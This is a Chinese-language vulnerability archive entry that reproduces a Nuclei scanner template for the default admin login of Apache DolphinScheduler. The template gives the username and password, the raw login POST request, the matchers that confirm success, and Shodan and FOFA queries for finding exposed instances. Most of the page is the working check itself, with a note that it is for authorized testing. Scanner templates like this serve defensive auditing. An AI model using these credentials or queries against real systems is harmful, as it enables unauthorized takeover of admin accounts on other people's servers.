---
title: 'dolphinscheduler-default-login: Apache DolphinScheduler Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache DolphinScheduler
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/dolphinscheduler-default-login.yaml
biupoc_url: https://poc.biu.life/ti/HgFOWwlp-_FvW1ZlN7y1yy0I5ZvAYJr1nk2Snx-xcbLUoeTYNxCLhwhocgzwRdYTTaqIK73gAocEvZtFsHOBaN_HVtIoF2eze1GWxA
references:
- https://s4e.io/tools/apache-dolphinscheduler-default-login-scanner
- https://github.com/apache/dolphinscheduler/issues/16391
- https://github.com/apache/dolphinscheduler/discussions/15453
- https://github.com/apache/incubator-dolphinscheduler/issues/4881
- https://docs.escape.tech/documentation/reference/vulnerabilities/dolphinscheduler_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/dolphinscheduler-default-login.yaml
- https://medium.com/@ApacheDolphinScheduler/a-beginner-friendly-guide-to-apache-dolphinscheduler-hands-on-cloud-native-job-scheduling-84d4a0f660a3
- https://dev.to/chen_debra_3060b21d12b1b0/quick-start-guide-for-dolphinscheduler-installation-and-configuration-using-docker-compose-39g6
- https://github.com/apache/dolphinscheduler/issues/4129
- https://dolphinscheduler.apache.org/
---

# dolphinscheduler-default-login: Apache DolphinScheduler Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HgFOWwlp-_FvW1ZlN7y1yy0I5ZvAYJr1nk2Snx-xcbLUoeTYNxCLhwhocgzwRdYTTaqIK73gAocEvZtFsHOBaN_HVtIoF2eze1GWxA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache DolphinScheduler
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache DolphinScheduler default admin credentials were discovered.shodan: http.title:"DolphinScheduler"fofa: title="DolphinScheduler"

## PoC

```yaml
id: dolphinscheduler-default-login

info:
  name: Apache DolphinScheduler Default Login
  author: For3stCo1d
  severity: high
  description: Apache DolphinScheduler default admin credentials were discovered.
  reference:
    - https://github.com/apache/dolphinscheduler
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:dolphinscheduler:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.title:"DolphinScheduler"
    product: dolphinscheduler
    vendor: apache
  tags: apache,dolphinscheduler,default-login,oss,vuln

http:
  - raw:
      - |
        POST /dolphinscheduler/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        userName={{user}}&userPassword={{pass}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - dolphinscheduler123

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"msg":"login success"'
          - '"sessionId":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210099b367cf13564ec1eee2d8d371b140ff1a025dfa7ab0cf0312b0ed32795ef487022100a596c327fb3eceec9563948fa98c9788539caf578911245ffcce82ca7083ff92:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dolphinscheduler-default-login-apache-dolphinscheduler-default-login.yaml`](../../pocs/2025/2025_dolphinscheduler-default-login-apache-dolphinscheduler-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/dolphinscheduler-default-login.yaml
- https://s4e.io/tools/apache-dolphinscheduler-default-login-scanner
- https://github.com/apache/dolphinscheduler/issues/16391
- https://github.com/apache/dolphinscheduler/discussions/15453
- https://github.com/apache/incubator-dolphinscheduler/issues/4881
- https://docs.escape.tech/documentation/reference/vulnerabilities/dolphinscheduler_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/dolphinscheduler-default-login.yaml
- https://medium.com/@ApacheDolphinScheduler/a-beginner-friendly-guide-to-apache-dolphinscheduler-hands-on-cloud-native-job-scheduling-84d4a0f660a3
- https://dev.to/chen_debra_3060b21d12b1b0/quick-start-guide-for-dolphinscheduler-installation-and-configuration-using-docker-compose-39g6
- https://github.com/apache/dolphinscheduler/issues/4129
- https://dolphinscheduler.apache.org/
